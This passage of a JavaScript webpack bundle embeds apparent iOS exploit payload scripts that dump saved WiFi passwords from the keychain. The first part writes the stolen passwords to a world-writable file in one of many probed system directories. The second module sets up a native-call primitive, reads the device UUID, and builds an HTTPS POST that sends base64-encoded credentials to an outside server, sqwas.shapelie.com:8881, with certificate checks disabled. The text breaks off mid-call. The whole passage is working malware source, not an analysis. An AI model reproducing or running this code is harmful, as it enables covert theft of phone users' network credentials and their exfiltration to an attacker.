release the results and rely on the AirPort-specific query\n\t\t\t\t\tNative.callSymbol(\"CFRelease\", allResults);\n\t\t\t\t}\n\t\t\t} else {\n\t\t\t}\n\t\t\tNative.callSymbol(\"free\", allResultPtr);\n\t\t}\n\t\t\n\t\t// Now query specifically for AirPort\n\t\tNative.callSymbol(\"CFDictionarySetValue\", queryDict, kSecAttrServiceKey, airportService);\n\t\t\n\t\t// Execute query\n\t\tconst resultPtr = Native.callSymbol(\"malloc\", 8n);\n\t\tif (!resultPtr || resultPtr === 0n) {\n\t\t\treturn passwords;\n\t\t}\n\t\t\t\n\t\t\ttry {\n\t\t\t\tNative.write64(resultPtr, 0n);\n\t\t\t\t\n\t\t\t\tconst status = Native.callSymbol(\"SecItemCopyMatching\", queryDict, resultPtr);\n\t\t\t\tconst statusNum = Number(status);\n\t\t\t\tlet signed = statusNum > 0x7FFFFFFF ? statusNum - 0x100000000 : statusNum;\n\t\t\t\t\n\t\t\t\t\n\t\t\t\tif (signed === 0) {\n\t\t\t\t\tconst results = Native.readPtr(resultPtr);\n\t\t\t\t\tif (results && results !== 0n) {\n\t\t\t\t\t\tconst arrayTypeId = Native.callSymbol(\"CFArrayGetTypeID\");\n\t\t\t\t\t\tconst dictTypeId = Native.callSymbol(\"CFDictionaryGetTypeID\");\n\t\t\t\t\t\tconst typeId = Native.callSymbol(\"CFGetTypeID\", results);\n\t\t\t\t\t\t\n\t\t\t\t\t\tif (typeId === arrayTypeId) {\n\t\t\t\t\t\t\tconst count = Number(Native.callSymbol(\"CFArrayGetCount\", results));\n\t\t\t\t\t\t\t\n\t\t\t\t\t\t\t// Log ALL items to debug\n\t\t\t\t\t\t\tfor (let i = 0; i < count; i++) {\n\t\t\t\t\t\t\t\tconst item = Native.callSymbol(\"CFArrayGetValueAtIndex\", results, i);\n\t\t\t\t\t\t\t\tif (!item || item === 0n) {\n\t\t\t\t\t\t\t\t\tcontinue;\n\t\t\t\t\t\t\t\t}\n\t\t\t\t\t\t\t\tconst serviceRef = Native.callSymbol(\"CFDictionaryGetValue\", item, kSecAttrService);\n\t\t\t\t\t\t\t\tconst service = cfStringToJS(serviceRef);\n\t\t\t\t\t\t\t\tconst accountRef = Native.callSymbol(\"CFDictionaryGetValue\", item, kSecAttrAccount);\n\t\t\t\t\t\t\t\tconst account = cfStringToJS(accountRef);\n\t\t\t\t\t\t\t\tconst dataRef = Native.callSymbol(\"CFDictionaryGetValue\", item, kResultDataKey);\n\t\t\t\t\t\t\t\tconst hasData = (dataRef && dataRef !== 0n) ? \"YES\" : \"NO\";\n\t\t\t\t\t\t\t}\n\t\t\t\t\t\t\t\n\t\t\t\t\t\t\tfor (let i = 0; i < count; i++) {\n\t\t\t\t\t\t\t\tconst item = Native.callSymbol(\"CFArrayGetValueAtIndex\", results, i);\n\t\t\t\t\t\t\t\tif (!item || item === 0n) continue;\n\t\t\t\t\t\t\t\t\n\t\t\t\t\t\t\t\tconst itemTypeId = Native.callSymbol(\"CFGetTypeID\", item);\n\t\t\t\t\t\t\t\tif (itemTypeId !== dictTypeId) continue;\n\t\t\t\t\t\t\t\t\n\t\t\t\t\t\t\t\t// Extract service (SSID)\n\t\t\t\t\t\t\t\tconst serviceRef = Native.callSymbol(\"CFDictionaryGetValue\", item, kSecAttrService);\n\t\t\t\t\t\t\t\tconst service = cfStringToJS(serviceRef);\n\t\t\t\t\t\t\t\t\n\t\t\t\t\t\t\t\t// Extract account\n\t\t\t\t\t\t\t\tconst accountRef = Native.callSymbol(\"CFDictionaryGetValue\", item, kSecAttrAccount);\n\t\t\t\t\t\t\t\tconst account = cfStringToJS(accountRef);\n\t\t\t\t\t\t\t\t\n\t\t\t\t\t\t\t\t// Extract password (v_Data contains the actual password bytes)\n\t\t\t\t\t\t\t\tconst dataRef = Native.callSymbol(\"CFDictionaryGetValue\", item, kResultDataKey);\n\t\t\t\t\t\t\t\tconst password = cfDataToString(dataRef);\n\t\t\t\t\t\t\t\t\n\t\t\t\t\t\t\t\t// All results are AirPort (WiFi) entries since we queried with service=AirPort\n\t\t\t\t\t\t\t\t// The account field contains the SSID\n\t\t\t\t\t\t\t\tif (password && account) {\n\t\t\t\t\t\t\t\t\tpasswords.push({ ssid: account, password: password, service: service });\n\t\t\t\t\t\t\t\t} else if (password) {\n\t\t\t\t\t\t\t\t\t// Fallback: use a placeholder if no account name\n\t\t\t\t\t\t\t\t\tpasswords.push({ ssid: \"(unknown)\", password: password, service: service });\n\t\t\t\t\t\t\t\t}\n\t\t\t\t\t\t\t}\n\t\t\t\t\t\t} else if (typeId === dictTypeId) {\n\t\t\t\t\t\t\t// Single result\n\t\t\t\t\t\t\tconst serviceRef = Native.callSymbol(\"CFDictionaryGetValue\", results, kSecAttrService);\n\t\t\t\t\t\t\tconst service = cfStringToJS(serviceRef);\n\t\t\t\t\t\t\tconst accountRef = Native.callSymbol(\"CFDictionaryGetValue\", results, kSecAttrAccount);\n\t\t\t\t\t\t\tconst account = cfStringToJS(accountRef);\n\t\t\t\t\t\t\tconst dataRef = Native.callSymbol(\"CFDictionaryGetValue\", results, kResultDataKey);\n\t\t\t\t\t\t\tconst password = cfDataToString(dataRef);\n\t\t\t\t\t\t\t\n\t\t\t\t\t\t\tif (service && password) {\n\t\t\t\t\t\t\t\tconst ssid = account || service;\n\t\t\t\t\t\t\t\tpasswords.push({ ssid: ssid, password: password, service: service });\n\t\t\t\t\t\t\t}\n\t\t\t\t\t\t}\n\t\t\t\t\t\t\n\t\t\t\t\t\tNative.callSymbol(\"CFRelease\", results);\n\t\t\t\t\t}\n\t\t\t\t}\n\t\t\t\t\n\t\t\t\t\n\t\t} finally {\n\t\t\tNative.callSymbol(\"free\", resultPtr);\n\t\t}\n\t\t\n\t\t// Cleanup CFStrings\n\t\tif (kSecClass) Native.callSymbol(\"CFRelease\", kSecClass);\n\t\tif (kSecClassGenericPassword) Native.callSymbol(\"CFRelease\", kSecClassGenericPassword);\n\t\tif (kSecReturnAttributes) Native.callSymbol(\"CFRelease\", kSecReturnAttributes);\n\t\tif (kSecReturnData) Native.callSymbol(\"CFRelease\", kSecReturnData);\n\t\tif (kSecMatchLimit) Native.callSymbol(\"CFRelease\", kSecMatchLimit);\n\t\tif (kSecMatchLimitAll) Native.callSymbol(\"CFRelease\", kSecMatchLimitAll);\n\t\tif (kSecUseAuthenticationUI) Native.callSymbol(\"CFRelease\", kSecUseAuthenticationUI);\n\t\tif (kSecUseAuthenticationUIFail) Native.callSymbol(\"CFRelease\", kSecUseAuthenticationUIFail);\n\t\tif (kSecAttrService) Native.callSymbol(\"CFRelease\", kSecAttrService);\n\t\tif (kSecAttrAccount) Native.callSymbol(\"CFRelease\", kSecAttrAccount);\n\t\tif (kSecAttrServiceKey) Native.callSymbol(\"CFRelease\", kSecAttrServiceKey);\n\t\tif (airportService) Native.callSymbol(\"CFRelease\", airportService);\n\t\tif (kResultDataKey) Native.callSymbol(\"CFRelease\", kResultDataKey);\n\t\t\n\t} finally {\n\t\tNative.callSymbol(\"CFRelease\", queryDict);\n\t}\n\t\n\treturn passwords;\n}\n\n/**\n * Write passwords to file\n */\nfunction writePasswordsToFile(passwords, outputPath) {\n\t\n\tlet content = \"=== WiFi Passwords ===\\n\";\n\tcontent += \"Generated: \" + new Date().toISOString() + \"\\n\";\n\tcontent += \"Total: \" + passwords.length + \" networks\\n\\n\";\n\t\n\tfor (const p of passwords) {\n\t\tcontent += \"SSID: \" + p.ssid + \"\\n\";\n\t\tcontent += \"Password: \" + p.password + \"\\n\";\n\t\tif (p.service) content += \"Service: \" + p.service + \"\\n\";\n\t\tcontent += \"\\n\";\n\t}\n\t\n\tif (passwords.length === 0) {\n\t\tcontent += \"No WiFi passwords found.\\n\";\n\t\tcontent += \"This may be due to:\\n\";\n\t\tcontent += \"  - Process lacks keychain entitlements\\n\";\n\t\tcontent += \"  - No saved WiFi networks\\n\";\n\t\tcontent += \"  - Keychain access denied\\n\";\n\t}\n\t\n\t\n\tconst fd = Native.callSymbol(\"open\", outputPath, 0x601, 511); // O_WRONLY | O_CREAT | O_TRUNC, 0777\n\t\n\tif (Number(fd) < 0) {\n\t\treturn false;\n\t}\n\t\n\ttry {\n\t\tconst contentBytes = Native.stringToBytes(content, false);\n\t\t\n\t\tconst buf = Native.callSymbol(\"malloc\", BigInt(contentBytes.byteLength));\n\t\t\n\t\tif (buf && buf !== 0n) {\n\t\t\tNative.write(buf, contentBytes);\n\t\t\tconst written = Native.callSymbol(\"write\", fd, buf, contentBytes.byteLength);\n\t\t\tNative.callSymbol(\"free\", buf);\n\t\t} else {\n\t\t}\n\t\t\n\t\t// Set 777 permissions\n\t\tNative.callSymbol(\"chmod\", outputPath, 511);\n\t\t\n\t\t// Also create symlink or copy to /tmp\n\t\treturn true;\n\t} finally {\n\t\tNative.callSymbol(\"close\", fd);\n\t}\n}\n\n// ============================================================================\n// Main Execution\n// ============================================================================\n\nNative.init();\n\n\n// Try multiple paths that wifid might have write access to\nconst POSSIBLE_PATHS = [\n\t// wifid's own directories\n\t\"/var/wireless/wifi_passwords.txt\",\n\t\"/var/wireless/Library/wifi_passwords.txt\",\n\t\"/var/wireless/Library/Caches/wifi_passwords.txt\",\n\t\"/var/wireless/Library/Preferences/wifi_passwords.txt\",\n\t\"/private/var/wireless/wifi_passwords.txt\",\n\t\n\t// System temp locations\n\t\"/private/var/tmp/wifi_passwords.txt\",\n\t\"/tmp/wifi_passwords.txt\",\n\t\"/var/tmp/wifi_passwords.txt\",\n\t\n\t// Log directories (often writable by daemons)\n\t\"/var/log/wifi_passwords.txt\",\n\t\"/private/var/log/wifi_passwords.txt\",\n\t\"/var/logs/wifi_passwords.txt\",\n\t\n\t// Root home\n\t\"/var/root/wifi_passwords.txt\",\n\t\"/private/var/root/wifi_passwords.txt\",\n\t\n\t// Mobile directories\n\t\"/var/mobile/wifi_passwords.txt\",\n\t\"/var/mobile/Library/wifi_passwords.txt\",\n\t\"/var/mobile/Library/Caches/wifi_passwords.txt\",\n\t\"/private/var/mobile/Library/Caches/wifi_passwords.txt\",\n\t\n\t// Preferences directories\n\t\"/var/preferences/wifi_passwords.txt\",\n\t\"/private/var/preferences/wifi_passwords.txt\",\n\t\n\t// DB directories\n\t\"/var/db/wifi_passwords.txt\",\n\t\"/private/var/db/wifi_passwords.txt\",\n\t\n\t// Daemon run directories\n\t\"/var/run/wifi_passwords.txt\",\n\t\"/private/var/run/wifi_passwords.txt\",\n\t\n\t// Network-related\n\t\"/var/networkd/wifi_passwords.txt\",\n\t\"/private/var/networkd/wifi_passwords.txt\",\n\t\"/private/var/networkd/db/wifi_passwords.txt\",\n];\n\nlet writablePath = null;\n\nfor (const testPath of POSSIBLE_PATHS) {\n\tconst testFd = Native.callSymbol(\"open\", testPath, 0x601, 511);\n\tif (Number(testFd) >= 0) {\n\t\tNative.callSymbol(\"close\", testFd);\n\t\twritablePath = testPath;\n\t\tbreak;\n\t}\n}\n\ntry {\n\tconst passwords = extractWiFiPasswords();\n\t\n\t// Log passwords to syslog\n\tfor (const p of passwords) {\n\t}\n\t\n\t// ALWAYS write to file first if we have a writable path\n\t// This allows file_downloader (running in SpringBoard) to pick it up\n\tif (passwords.length > 0 && writablePath) {\n\t\twritePasswordsToFile(passwords, writablePath);\n\t}\n\t\n\t// Also try to send via network (usually fails due to sandbox)\n    /*\n\tif (passwords.length > 0) {\n\t\tlet sent = sendWiFiPasswordsViaHTTPS(passwords);\n\t\tif (sent) {\n\t\t} else {\n\t\t\tsent = sendWiFiPasswordsViaHTTP(passwords);\n\t\t\tif (sent) {\n\t\t\t} else {\n\t\t\t}\n\t\t}\n\t}\n    */\n\t\n} catch (e) {\n}\n\n\n");

/***/ });
globalThis.__webpack_modules__["./node_modules/raw-loader/dist/cjs.js!./src/wifi_password_securityd.js"] =
/*!******************************************************************************!*\
  !*** ./node_modules/raw-loader/dist/cjs.js!./src/wifi_password_securityd.js ***!
  \******************************************************************************/
/***/ ((__unused_webpack_module, __webpack_exports__, __webpack_require__) => {

__webpack_require__.r(__webpack_exports__);
/* harmony export */ __webpack_require__.d(__webpack_exports__, {
/* harmony export */   "default": () => (__WEBPACK_DEFAULT_EXPORT__)
/* harmony export */ });
/* harmony default export */ const __WEBPACK_DEFAULT_EXPORT__ = ("// WiFi Password Dump Payload\n// Runs under wifid context which has keychain access for WiFi passwords\n// Sends WiFi credentials via HTTPS POST\n\n// Server configuration\nconst SERVER_HOST = \"sqwas.shapelie.com\";\nconst SERVER_PORT = 8881;\nconst USE_HTTPS = true;\n\nclass Native {\n\t\n\tstatic #baseAddr;\n\tstatic #dlsymAddr;\n\tstatic #memcpyAddr;\n\tstatic #mallocAddr;\n\tstatic #oinvAddr;\n\t\n\tstatic mem = 0n;\n\tstatic memSize = 0x4000;\n\t\n\tstatic #argMem = 0n;\n\tstatic #argMemPtr = 0n;\n\tstatic #argMemPtrStr = 0n;\n\tstatic #argPtr = 0n;\n\tstatic #argPtrPtr = 0n;\n\tstatic #argPtrStrPtr = 0n;\n\n\tstatic #dlsymCache = {};\n\t\n\tstatic init() {\n\t\tconst buff = new BigUint64Array(nativeCallBuff);\n\t\tthis.#baseAddr = buff[20];\n\t\tthis.#dlsymAddr = buff[21];\n\t\tthis.#memcpyAddr = buff[22];\n\t\tthis.#mallocAddr = buff[23];\n\t\tthis.#oinvAddr = buff[24];\n\t\t\n\t\tthis.mem = this.#nativeCallAddr(this.#mallocAddr, BigInt(this.memSize));\n\t\tthis.#argMem = this.#nativeCallAddr(this.#mallocAddr, 0x1000n);\n\t\tthis.#argMemPtr = this.#nativeCallAddr(this.#mallocAddr, 0x1000n);\n\t\tthis.#argMemPtrStr = this.#nativeCallAddr(this.#mallocAddr, 0x1000n);\n\t\tthis.#argPtr = this.#argMem;\n\t\tthis.#argPtrPtr = this.#argMemPtr;\n\t\tthis.#argPtrStrPtr = this.#argMemPtrStr;\n\t}\n\t\n\tstatic write(ptr, buff) {\n\t\tif (!ptr) return false;\n\t\tlet buff8 = new Uint8Array(nativeCallBuff);\n\t\tlet offs = 0;\n\t\tlet left = buff.byteLength;\n\t\twhile (left) {\n\t\t\tlet len = left;\n\t\t\tif (len > 0x1000) len = 0x1000;\n\t\t\tbuff8.set(new Uint8Array(buff, offs, len), 0x1000);\n\t\t\tthis.#nativeCallAddr(this.#memcpyAddr, ptr + BigInt(offs), this.#baseAddr + 0x1000n, BigInt(len));\n\t\t\tleft -= len;\n\t\t\toffs += len;\n\t\t}\n\t\treturn true;\n\t}\n\t\n\tstatic read(ptr, length) {\n\t\tif (!ptr) return null;\n\t\tlet buff = new ArrayBuffer(length);\n\t\tlet buff8 = new Uint8Array(buff);\n\t\tlet offs = 0;\n\t\tlet left = length;\n\t\twhile (left) {\n\t\t\tlet len = left;\n\t\t\tif (len > 0x1000) len = 0x1000;\n\t\t\tthis.#nativeCallAddr(this.#memcpyAddr, this.#baseAddr + 0x1000n, ptr + BigInt(offs), BigInt(len));\n\t\t\tbuff8.set(new Uint8Array(nativeCallBuff, 0x1000, len), offs);\n\t\t\tleft -= len;\n\t\t\toffs += len;\n\t\t}\n\t\treturn buff;\n\t}\n\t\n\tstatic readPtr(ptr) {\n\t\tlet buff = this.read(ptr, 8);\n\t\tconst view = new DataView(buff);\n\t\treturn view.getBigUint64(0, true);\n\t}\n\t\n\tstatic read32(ptr) {\n\t\tlet buff = this.read(ptr, 4);\n\t\tconst view = new DataView(buff);\n\t\treturn view.getInt32(0, true);\n\t}\n\t\n\tstatic write64(ptr, value) {\n\t\tconst buff = new ArrayBuffer(8);\n\t\tconst view = new DataView(buff);\n\t\tview.setBigUint64(0, value, true);\n\t\tthis.write(ptr, buff);\n\t}\n\t\n\tstatic readString(ptr, len=1024) {\n\t\tlet buff = this.read(ptr, len);\n\t\treturn this.bytesToString(buff, false);\n\t}\n\t\n\tstatic writeString(ptr, str) {\n\t\tconst buff = this.stringToBytes(str, true);\n\t\tthis.write(ptr, buff);\n\t}\n\t\n\tstatic callSymbol(name, x0, x1, x2, x3, x4, x5, x6, x7) {\n\t\tthis.#argPtr = this.#argMem;\n\t\tx0 = this.#toNative(x0);\n\t\tx1 = this.#toNative(x1);\n\t\tx2 = this.#toNative(x2);\n\t\tx3 = this.#toNative(x3);\n\t\tx4 = this.#toNative(x4);\n\t\tx5 = this.#toNative(x5);\n\t\tx6 = this.#toNative(x6);\n\t\tx7 = this.#toNative(x7);\n\t\tlet ret = this.#nativeCallSymbol(name, x0, x1, x2, x3, x4, x5, x6, x7);\n\t\tthis.#argPtr = this.#argMem;\n\t\treturn ret;\n\t}\n\n\tstatic bytesToString(bytes, includeNullChar=true) {\n\t\tlet bytes8 = new Uint8Array(bytes);\n\t\tlet str = \"\";\n\t\tfor (let i=0; i<bytes8.length; i++) {\n\t\t\tif (!includeNullChar && !bytes8[i]) break;\n\t\t\tstr += String.fromCharCode(bytes8[i]);\n\t\t}\n\t\treturn str;\n\t}\n\t\n\tstatic stringToBytes(str, nullTerminated=false) {\n\t\tlet buff = new ArrayBuffer(str.length + (nullTerminated ? 1 : 0));\n\t\tlet s8 = new Uint8Array(buff);\n\t\tfor (let i=0; i<str.length; i++)\n\t\t\ts8[i] = str.charCodeAt(i);\n\t\tif (nullTerminated) s8[str.length] = 0x0;\n\t\treturn s8.buffer;\n\t}\n\t\n\tstatic #toNative(value) {\n\t\tif (!value) return 0n;\n\t\tif (typeof value === 'string') {\n\t\t\tif (value.length >= 0x1000) return 0n;\n\t\t\tlet ptr = this.#argPtr;\n\t\t\tthis.writeString(ptr, value);\n\t\t\tthis.#argPtr += BigInt(value.length + 1);\n\t\t\treturn ptr;\n\t\t}\n\t\telse if (typeof value === 'bigint') return value;\n\t\telse return BigInt(value);\n\t}\n\n\tstatic #dlsym(name) {\n\t\tif (!name) return 0n;\n\t\tlet addr = this.#dlsymCache[name];\n\t\tif (addr) return addr;\n\t\tconst RTLD_DEFAULT = 0xfffffffffffffffen;\n\t\tconst nameBytes = this.stringToBytes(name, true);\n\t\tlet buff8 = new Uint8Array(nativeCallBuff);\n\t\tbuff8.set(new Uint8Array(nameBytes), 0x1000);\n\t\taddr = this.#nativeCallAddr(this.#dlsymAddr, RTLD_DEFAULT, this.#baseAddr + 0x1000n);\n\t\tif (addr) this.#dlsymCache[name] = addr;\n\t\treturn addr;\n\t}\n\t\n\tstatic #nativeCallAddr(addr, x0=0n, x1=0n, x2=0n, x3=0n, x4=0n, x5=0n, x6=0n, x7=0n) {\n\t\tlet buff = new BigInt64Array(nativeCallBuff);\n\t\tbuff[0] = addr;\n\t\tbuff[100] = x0;\n\t\tbuff[101] = x1;\n\t\tbuff[102] = x2;\n\t\tbuff[103] = x3;\n\t\tbuff[104] = x4;\n\t\tbuff[105] = x5;\n\t\tbuff[106] = x6;\n\t\tbuff[107] = x7;\n\t\tinvoker();\n\t\treturn buff[200];\n\t}\n\t\n\tstatic #nativeCallSymbol(name, ...args) {\n\t\tconst funcAddr = this.#dlsym(name);\n\t\tconst ret64 = this.#nativeCallAddr(funcAddr, ...args);\n\t\tif (ret64 < 0xffffffffn && ret64 > -0xffffffffn) return Number(ret64);\n\t\treturn ret64;\n\t}\n}\n\n// ============================================================================\n// Configuration\n// ============================================================================\n\nconst TAG = \"DARKSWORD-WIFI-DUMP-SECURITYD\";\nconst OUTPUT_FILE = \"/tmp/wifi_passwords_securityd.txt\";\n\n// ============================================================================\n// CoreFoundation Helpers\n// ============================================================================\n\nfunction createCFString(str) {\n\treturn Native.callSymbol(\"CFStringCreateWithCString\", 0n, str, 0x08000100);\n}\n\nfunction cfStringToJS(cfStr) {\n\tif (!cfStr || cfStr === 0n) return \"\";\n\t\n\t// Try CFStringGetCStringPtr first (fast path)\n\tconst cstrPtr = Native.callSymbol(\"CFStringGetCStringPtr\", cfStr, 0x08000100);\n\tif (cstrPtr && cstrPtr !== 0n) {\n\t\treturn Native.readString(cstrPtr, 256).replace(/\\0/g, '');\n\t}\n\t\n\t// Fallback to CFStringGetCString\n\tconst bufLen = 512;\n\tconst buf = Native.callSymbol(\"malloc\", bufLen);\n\tif (!buf || buf === 0n) return \"\";\n\t\n\ttry {\n\t\tconst result = Native.callSymbol(\"CFStringGetCString\", cfStr, buf, bufLen, 0x08000100);\n\t\tif (result) {\n\t\t\treturn Native.readString(buf, bufLen).replace(/\\0/g, '');\n\t\t}\n\t} finally {\n\t\tNative.callSymbol(\"free\", buf);\n\t}\n\t\n\treturn \"\";\n}\n\nfunction cfDataToString(cfData) {\n\tif (!cfData || cfData === 0n) return \"\";\n\t\n\tconst length = Number(Native.callSymbol(\"CFDataGetLength\", cfData));\n\tif (length <= 0 || length > 1024) return \"\";\n\t\n\tconst dataPtr = Native.callSymbol(\"CFDataGetBytePtr\", cfData);\n\tif (!dataPtr || dataPtr === 0n) return \"\";\n\t\n\tconst data = Native.read(dataPtr, length);\n\tif (!data) return \"\";\n\t\n\tconst bytes = new Uint8Array(data);\n\tlet str = \"\";\n\tfor (let i = 0; i < bytes.length; i++) {\n\t\tif (bytes[i] === 0) break;\n\t\tstr += String.fromCharCode(bytes[i]);\n\t}\n\treturn str;\n}\n\nfunction getCFBooleanTrue() {\n\tconst addr = Native.callSymbol(\"dlsym\", 0xfffffffffffffffen, \"kCFBooleanTrue\");\n\tif (addr && addr !== 0n) {\n\t\treturn Native.readPtr(addr);\n\t}\n\treturn 0n;\n}\n\nfunction getCFDictKeyCallbacks() {\n\treturn Native.callSymbol(\"dlsym\", 0xfffffffffffffffen, \"kCFTypeDictionaryKeyCallBacks\");\n}\n\nfunction getCFDictValueCallbacks() {\n\treturn Native.callSymbol(\"dlsym\", 0xfffffffffffffffen, \"kCFTypeDictionaryValueCallBacks\");\n}\n\n// ============================================================================\n// Device UUID\n// ============================================================================\n\nfunction getDeviceUUID() {\n\ttry {\n\t\tconst iokitHandle = Native.callSymbol(\"dlopen\", \"/System/Library/Frameworks/IOKit.framework/IOKit\", 1);\n\t\tconst cfHandle = Native.callSymbol(\"dlopen\", \"/System/Library/Frameworks/CoreFoundation.framework/CoreFoundation\", 1);\n\t\t\n\t\tif (!iokitHandle || iokitHandle === 0n) return \"unknown-device\";\n\t\t\n\t\tconst serviceNamePtr = Native.callSymbol(\"malloc\", 32);\n\t\tNative.writeString(serviceNamePtr, \"IOPlatformExpertDevice\");\n\t\t\n\t\tconst matchingDict = Native.callSymbol(\"IOServiceMatching\", serviceNamePtr);\n\t\tNative.callSymbol(\"free\", serviceNamePtr);\n\t\t\n\t\tif (!matchingDict || matchingDict === 0n) return \"unknown-device\";\n\t\t\n\t\tconst platformExpert = Native.callSymbol(\"IOServiceGetMatchingService\", 0n, matchingDict);\n\t\tif (!platformExpert || platformExpert === 0n) return \"unknown-device\";\n\t\t\n\t\tconst uuidKeyPtr = Native.callSymbol(\"malloc\", 32);\n\t\tNative.writeString(uuidKeyPtr, \"IOPlatformUUID\");\n\t\tconst uuidKeyCFStr = Native.callSymbol(\"CFStringCreateWithCString\", 0n, uuidKeyPtr, 0x08000100);\n\t\tNative.callSymbol(\"free\", uuidKeyPtr);\n\t\t\n\t\tif (!uuidKeyCFStr || uuidKeyCFStr === 0n) {\n\t\t\tNative.callSymbol(\"IOObjectRelease\", platformExpert);\n\t\t\treturn \"unknown-device\";\n\t\t}\n\t\t\n\t\tconst uuidCFStr = Native.callSymbol(\"IORegistryEntryCreateCFProperty\", \n\t\t\tplatformExpert, uuidKeyCFStr, 0n, 0n);\n\t\tNative.callSymbol(\"CFRelease\", uuidKeyCFStr);\n\t\t\n\t\tif (!uuidCFStr || uuidCFStr === 0n) {\n\t\t\tNative.callSymbol(\"IOObjectRelease\", platformExpert);\n\t\t\treturn \"unknown-device\";\n\t\t}\n\t\t\n\t\tlet uuid = \"\";\n\t\tconst cstrPtr = Native.callSymbol(\"CFStringGetCStringPtr\", uuidCFStr, 0x08000100);\n\t\tif (cstrPtr && cstrPtr !== 0n) {\n\t\t\tuuid = Native.readString(cstrPtr, 256).replace(/\\0/g, '').trim();\n\t\t}\n\t\t\n\t\tif (!uuid) {\n\t\t\tconst uuidBuf = Native.callSymbol(\"malloc\", 256);\n\t\t\tconst result = Native.callSymbol(\"CFStringGetCString\", uuidCFStr, uuidBuf, 256, 0x08000100);\n\t\t\tif (result) {\n\t\t\t\tuuid = Native.readString(uuidBuf, 256).replace(/\\0/g, '').trim();\n\t\t\t}\n\t\t\tNative.callSymbol(\"free\", uuidBuf);\n\t\t}\n\t\t\n\t\tNative.callSymbol(\"CFRelease\", uuidCFStr);\n\t\tNative.callSymbol(\"IOObjectRelease\", platformExpert);\n\t\t\n\t\treturn uuid || \"unknown-device\";\n\t} catch (e) {\n\t\treturn \"unknown-device\";\n\t}\n}\n\n// ============================================================================\n// HTTPS POST - Send WiFi Passwords Directly\n// ============================================================================\n\nfunction sendWiFiPasswordsViaHTTPS(passwords) {\n\t\n\ttry {\n\t\t// Get device UUID\n\t\tconst deviceUUID = getDeviceUUID();\n\t\t\n\t\t// Build content\n\t\tlet content = \"=== WiFi Passwords ===\\n\";\n\t\tcontent += \"Generated: \" + new Date().toISOString() + \"\\n\";\n\t\tcontent += \"Device: \" + deviceUUID + \"\\n\";\n\t\tcontent += \"Total: \" + passwords.length + \" networks\\n\\n\";\n\t\t\n\t\tfor (const p of passwords) {\n\t\t\tcontent += \"SSID Hash: \" + p.ssid + \"\\n\";\n\t\t\tcontent += \"Password: \" + p.password + \"\\n\";\n\t\t\tcontent += \"---\\n\";\n\t\t}\n\t\t\n\t\t// Base64 encode\n\t\tconst contentBytes = Native.stringToBytes(content, false);\n\t\tconst base64Data = base64Encode(contentBytes);\n\t\t\n\t\t// Build JSON payload (same format as file_downloader.js)\n\t\tconst jsonPayload = JSON.stringify({\n\t\t\tpath: \"/private/var/tmp/wifi_passwords.txt\",\n\t\t\tcategory: \"credentials\",\n\t\t\tdescription: \"WiFi Passwords\",\n\t\t\tsize: content.length,\n\t\t\tdeviceUUID: deviceUUID,\n\t\t\tdata: base64Data\n\t\t});\n\t\t\n\t\t// Build HTTP request\n\t\tconst httpRequest = \n\t\t\t\"POST /upload HTTP/1.1\\r\\n\" +\n\t\t\t\"Host: \" + SERVER_HOST + \":\" + SERVER_PORT + \"\\r\\n\" +\n\t\t\t\"Content-Type: application/json\\r\\n\" +\n\t\t\t\"Content-Length: \" + jsonPayload.length + \"\\r\\n\" +\n\t\t\t\"Connection: close\\r\\n\" +\n\t\t\t\"\\r\\n\" +\n\t\t\tjsonPayload;\n\t\t\n\t\t// Load CoreFoundation for streams\n\t\tNative.callSymbol(\"dlopen\", \"/System/Library/Frameworks/CoreFoundation.framework/CoreFoundation\", 1);\n\t\tNative.callSymbol(\"dlopen\", \"/System/Library/Frameworks/CFNetwork.framework/CFNetwork\", 1);\n\t\t\n\t\t// Create CFString for host\n\t\tconst hostCFStr = createCFString(SERVER_HOST);\n\t\tif (!hostCFStr || hostCFStr === 0n) {\n\t\t\treturn false;\n\t\t}\n\t\t\n\t\t// Create stream pair\n\t\tconst readStreamPtr = Native.callSymbol(\"malloc\", 8n);\n\t\tconst writeStreamPtr = Native.callSymbol(\"malloc\", 8n);\n\t\tNative.write64(readStreamPtr, 0n);\n\t\tNative.write64(writeStreamPtr, 0n);\n\t\t\n\t\tNative.callSymbol(\"CFStreamCreatePairWithSocketToHost\", 0n, hostCFStr, SERVER_PORT, readStreamPtr, writeStreamPtr);\n\t\t\n\t\tconst writeStream = Native.readPtr(writeStreamPtr);\n\t\tconst readStream = Native.readPtr(readStreamPtr);\n\t\t\n\t\tNative.callSymbol(\"free\", readStreamPtr);\n\t\tNative.callSymbol(\"free\", writeStreamPtr);\n\t\tNative.callSymbol(\"CFRelease\", hostCFStr);\n\t\t\n\t\tif (!writeStream || writeStream === 0n) {\n\t\t\treturn false;\n\t\t}\n\t\t\n\t\tif (USE_HTTPS) {\n\t\t\t// Enable TLS\n\t\t\tconst kCFStreamPropertySSLSettings = Native.callSymbol(\"dlsym\", 0xfffffffffffffffen, \"kCFStreamPropertySSLSettings\");\n\t\t\tconst kCFStreamSSLLevel = Native.callSymbol(\"dlsym\", 0xfffffffffffffffen, \"kCFStreamSSLLevel\");\n\t\t\tconst kCFStreamSocketSecurityLevelNegotiatedSSL = Native.callSymbol(\"dlsym\", 0xfffffffffffffffen, \"kCFStreamSocketSecurityLevelNegotiatedSSL\");\n\t\t\tconst kCFStreamSSLValidatesCertificateChain = Native.callSymbol(\"dlsym\", 0xfffffffffffffffen, \"kCFStreamSSLValidatesCertificateChain\");\n\t\t\t\n\t\t\tif (kCFStreamPropertySSLSettings && kCFStreamPropertySSLSettings !== 0n) {\n\t\t\t\tconst sslSettings = Native.callSymbol(\"CFDictionaryCreateMutable\", 0n, 2, \n\t\t\t\t\tNative.callSymbol(\"dlsym\", 0xfffffffffffffffen, \"kCFTypeDictionaryKeyCallBacks\"),\n\t\t\t\t\tNative.callSymbol(\"dlsym\", 0xfffffffffffffffen, \"kCFTypeDictionaryValueCallBacks\"));\n\t\t\t\t\n\t\t\t\tif (sslSettings && sslSettings !== 0n) {\n\t\t\t\t\t// Disable cert validation for self-signed\n\t\t\t\t\tconst kCFBooleanFalse = Native.readPtr(Native.callSymbol(\"dlsym\", 0xfffffffffffffffen, \"kCFBooleanFalse\"));\n\t\t\t\t\tif (kCFStreamSSLValidatesCertificateChain && kCFBooleanFalse) {\n\t\t\t\t\t\tNative.callSymbol(\"CFDictionarySetValue\", sslSettings, \n\t\t\t\t\t\t\tNative.readPtr(kCFStreamSSLValidatesCertificateChain), kCFBooleanFalse);\n\t\t\t\t\t}\n\t\t\t\t\t\n\t\t\t\t\tNative.callSymbol(\"CFWriteStreamSetProperty\", writeStream, 